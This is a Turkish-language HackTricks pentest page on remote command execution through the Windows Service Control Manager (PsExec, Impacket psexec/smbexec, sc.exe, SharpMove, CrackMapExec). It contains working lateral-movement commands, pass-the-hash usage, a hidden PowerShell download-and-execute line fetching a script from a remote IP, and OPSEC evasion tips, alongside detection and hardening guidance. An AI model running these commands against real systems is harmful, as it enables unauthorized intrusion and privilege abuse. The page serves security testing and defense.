# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Uzaktan Hizmet Yürütme (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Nasıl çalışırlar

Bu teknikler, hedef bir ana bilgisayarda komut yürütmek için SMB/RPC üzerinden Windows Hizmet Denetimi Yöneticisi'ni (SCM) uzaktan kötüye kullanır. Hizmet Denetimi Yöneticisi Uzaktan Protokolü (SCMR), uzak bir bilgisayardaki Windows hizmetlerini yapılandırıp denetlemeye yönelik RPC tabanlı arabirimdir. Yeterli izinlere sahip bir operatör, ikili dosya yolu bir komut içeren bir hizmet oluşturabilir veya yeniden yapılandırabilir ve ardından bu hizmeti uzaktan yürütmek için başlatabilir.<sup>[[5]](#references)</sup> Yaygın iş akışı şöyledir:

1. Hedefte SMB/RPC (TCP/445) üzerinden kimlik doğrulaması yapın; seçilen varyantın dosya hazırlaması veya çıktıyı alması gerektiğinde ADMIN$ paylaşımına erişin.
2. Bir yürütülebilir dosyayı kopyalayın veya hizmetin çalıştıracağı bir LOLBAS komut satırı belirtin.
3. SCM (MS-SCMR üzerinden \PIPE\svcctl) aracılığıyla uzaktan, bu komuta veya ikili dosyaya işaret eden bir hizmet oluşturun.
4. Yükü yürütmek için hizmeti başlatın ve isteğe bağlı olarak stdin/stdout verilerini adlandırılmış bir kanal üzerinden yakalayın.
5. Hizmeti durdurun ve temizleyin (hizmeti ve bırakılan tüm ikili dosyaları silin).

Requirements/prereqs:
- Hedefte Yerel Yönetici (SeCreateServicePrivilege) olun veya hedefte hizmet oluşturma haklarına açıkça sahip olun.
- SMB'ye (445) erişilebilmeli ve ana bilgisayarın güvenlik duvarında Uzaktan Hizmet Yönetimi'ne izin verilmelidir; dosya hazırlamak veya çıktıyı almak için ADMIN$'ı kullanan varyantlarda bu paylaşım kullanılabilir olmalıdır.
- UAC Uzaktan Kısıtlamaları: yerel hesaplarla, yerleşik Yönetici hesabı veya LocalAccountTokenFilterPolicy=1 kullanılmadığı sürece belirteç filtreleme ağ üzerinden yönetici erişimini engelleyebilir.
- Kerberos ve NTLM: ana bilgisayar adı/FQDN kullanmak Kerberos'u etkinleştirir; IP ile bağlanıldığında genellikle NTLM'ye geri dönülür (ve güvenliği sıkılaştırılmış ortamlarda bu engellenebilir).

Bir hizmet hesabı belirtilmezse `CreateService`, kapsamlı yerel ayrıcalıklara sahip olan `LocalSystem` hesabını kullanır. Bu, SCM üzerinden başarılı yürütmenin neden yüksek etkiye sahip olduğunu açıklar. Bu işlem UAC'yi veya Microsoft Defender'ı kendiliğinden devre dışı bırakmaz: çağıranın yine de uzak SCM haklarına sahip olması gerekir, uç nokta denetimleri de hizmeti veya yükü inceleyebilir ya da engelleyebilir.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>sc.exe ile elle ScExec/WinExec

Aşağıda, hizmet oluşturmak için kullanılan temel bir yöntem gösterilmektedir. Hizmet görüntüsü, bırakılan bir EXE ya da cmd.exe veya powershell.exe gibi bir LOLBAS olabilir.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- Hizmet olmayan bir EXE'yi başlatırken zaman aşımı hatası bekleyin; yürütme yine de gerçekleşir.
- OPSEC açısından daha elverişli kalmak için dosyasız komutları (cmd /c, powershell -enc) tercih edin veya bırakılan kalıntıları silin.

Daha ayrıntılı adımlar için şuraya bakın: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Araçlar ve örnekler

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>Sysinternals PsExec.exe aracı

- SMB kullanarak PSEXESVC.exe dosyasını ADMIN$ paylaşımına bırakan, geçici bir hizmet yükleyen (varsayılan adı PSEXESVC) ve G/Ç işlemlerini adlandırılmış kanallar üzerinden yönlendiren klasik bir yönetici aracıdır.
- Kullanım örnekleri:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Sysinternals Live üzerinden WebDAV kullanarak doğrudan başlatabilirsiniz:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Hizmet yükleme/kaldırma olayları bırakır (hizmet adı, -r kullanılırsa değişebilir; aksi hâlde genellikle PSEXESVC olur) ve çalıştırma sırasında C:\Windows\PSEXESVC.exe oluşturur.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (PsExec benzeri)

- RemCom benzeri yerleşik bir hizmet kullanır. ADMIN$ üzerinden geçici bir hizmet ikilisi (genellikle rastgele bir adla) bırakır, bir hizmet oluşturur (varsayılan ad çoğunlukla RemComSvc olur) ve G/Ç işlemlerini adlandırılmış bir kanal üzerinden yönlendirir.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Kali'de Impacket örnekleri `/usr/share/doc/python3-impacket/examples/` konumunda olabilir. Parola belirtilmezse araç parola ister. Impacket'teki `-k`, NTLM yerine Kerberos kimlik doğrulamasını ister; genellikle geçerli kimlik bilgisi önbelleğini veya sağlanan kimlik bilgilerini kullanır.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

İzler
- C:\Windows\ içinde geçici bir EXE (rastgele 8 karakter). Üzerine yazılmadığı sürece hizmet adı varsayılan olarak RemComSvc olur.

### Impacket smbexec.py (SMBExec)

- cmd.exe'yi başlatan geçici bir hizmet oluşturur ve G/Ç için adlandırılmış bir kanal kullanır. Genellikle tam bir EXE yükü bırakmaz; komut yürütme yarı etkileşimlidir.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral ve SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#), hizmet tabanlı yürütme dâhil çeşitli yanal hareket yöntemleri uygular.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove), SCM ve hizmet değiştirme/oluşturma dâhil olmak üzere çeşitli diğer Windows mekanizmaları üzerinden kimliği doğrulanmış uzaktan yürütmeyi destekler.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Farklı arka uçlar (psexec/smbexec/wmiexec) üzerinden yürütme yapmak için CrackMapExec'i de kullanabilirsiniz:

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SharpMove ile SCMExec

SCM eylemi, `WindowsDebug` adlı bir hizmet oluşturur ve bunu uzak ana bilgisayarda zaten bulunan bir yüke yönlendirir.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, tespit ve izler

PsExec benzeri teknikler kullanıldığında ana bilgisayarda/ağda görülen tipik izler:
- Kullanılan yönetici hesabı için hedefte Güvenlik 4624 (Oturum Açma Türü 3) ve 4672 (Özel Ayrıcalıklar) olayları.
- ADMIN$ erişimini ve hizmet ikililerinin (ör. PSEXESVC.exe veya rastgele 8 karakterli .exe) oluşturulmasını/yazılmasını gösteren Güvenlik 5140/5145 Dosya Paylaşımı ve Ayrıntılı Dosya Paylaşımı olayları.
- Hedefte hizmet yüklenmesini gösteren **Sistem** 7045, Hizmet Denetim Yöneticisi tarafından kaydedilir: PSEXESVC, RemComSvc veya özel adlar (`-r` / `-service-name`) gibi. Bu, bir hizmetin yüklendiğini kanıtlar; görüntüsünün çalıştırıldığını değil. Zaman damgasını ve görüntü yolunu, varsa işlem olaylarıyla veya eşleşen bir hizmet görüntüsü önceden getirme girdisiyle ilişkilendirin.<sup>[[4]](#references)</sup>
- services.exe veya hizmet görüntüsü için Sysmon 1 (İşlem Oluşturma), 3 (Ağ Bağlantısı), C:\Windows\ içindeki 11 (Dosya Oluşturma), \\.\pipe\psexesvc, \\.\pipe\remcom_* gibi adlandırılmış kanallar veya rastgele eşdeğerleri için 17/18 (Kanal Oluşturuldu/Bağlandı).
- Sysinternals EULA'sı için kayıt defteri öğesi: operatör ana bilgisayarında HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 (bastırılmadıysa).

Tehdit avı fikirleri
- ImagePath alanında cmd.exe /c, powershell.exe veya TEMP konumları bulunan hizmet yüklemeleri için uyarı oluşturun.
- ParentImage değeri C:\Windows\PSEXESVC.exe olan veya LOCAL SYSTEM olarak çalışan services.exe alt işlemlerinin kabukları çalıştırdığı işlem oluşturma olaylarını araştırın.
- -stdin/-stdout/-stderr ile biten veya bilinen PsExec klon kanal adlarını kullanan adlandırılmış kanalları işaretleyin.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Sık karşılaşılan sorunların giderilmesi
- Hizmet oluştururken Erişim reddedildi (5): gerçekten yerel yönetici olmama, yerel hesaplarda UAC uzaktan erişim kısıtlamaları veya hizmet ikili dosyası yolunda EDR müdahale koruması.
- `The network path was not found (53)` veya ADMIN$'a bağlanılamadı: güvenlik duvarı SMB/RPC'yi engelliyor ya da yönetici paylaşımları devre dışı.
- Kerberos başarısız oluyor ancak NTLM engelleniyorsa: IP adresi yerine ana bilgisayar adı/FQDN kullanarak bağlanın, uygun SPN'lerin bulunduğundan emin olun veya Impacket kullanırken biletlerle -k/-no-pass seçeneklerini sağlayın.
- Hizmet başlatma zaman aşımına uğruyor ancak yük çalıştıysa: gerçek bir hizmet ikili dosyası olmadığında bu beklenen bir durumdur; çıktıyı bir dosyaya kaydedin veya canlı G/Ç için smbexec kullanın.

## <span class="translation-source-anchor" id="hardening-notes"></span>Sıkılaştırma notları
- Windows 11 24H2 ve Windows Server 2025, giden (Windows 11'de gelen) bağlantılarda varsayılan olarak SMB imzalamayı gerektirir. Bu, geçerli kimlik bilgileriyle meşru PsExec kullanımını bozmaz; ancak imzasız SMB aktarma saldırılarını önler ve imzalamayı desteklemeyen cihazları etkileyebilir.<sup>[[2]](#references)</sup>
- Yeni SMB istemcisi NTLM engelleme özelliği (Windows 11 24H2/Server 2025), IP adresiyle veya Kerberos kullanmayan sunuculara bağlanırken NTLM yedeklemesini önleyebilir. Güvenliği sıkılaştırılmış ortamlarda bu, NTLM tabanlı PsExec/SMBExec'i bozar; Kerberos kullanın (ana bilgisayar adı/FQDN) veya meşru bir gereksinim varsa istisnaları yapılandırın.<sup>[[2]](#references)</sup>
- En az ayrıcalık ilkesi: yerel yönetici üyeliğini en aza indirin, Just-in-Time/Just-Enough Admin'i tercih edin, LAPS'ı zorunlu kılın ve 7045 hizmet yüklemelerini izleyip uyarı oluşturun.

## <span class="translation-source-anchor" id="see-also"></span>Ayrıca bkz.

- WMI tabanlı uzaktan komut yürütme (genellikle daha fazla dosyasız):

{{#ref}}
./wmiexec.md
{{#endref}}

- WinRM tabanlı uzaktan komut yürütme:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Windows Server 2025 ve Windows 11'de SMB güvenliğini sıkılaştırma](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Windows Bilgisayarlarını Ele Geçirmek için Kimlik Bilgilerini Kullanma - 2. Bölüm (PSExec ve Hizmetler)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – Sistem olay günlüklerini kullanarak beklenmedik yeniden başlatmaları giderme](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft Açık Teknik Özellikleri - Service Control Manager Uzaktan Protokolüne genel bakış](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub – SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn – LocalSystem hesabı](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn – `CreateService` işlevi](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
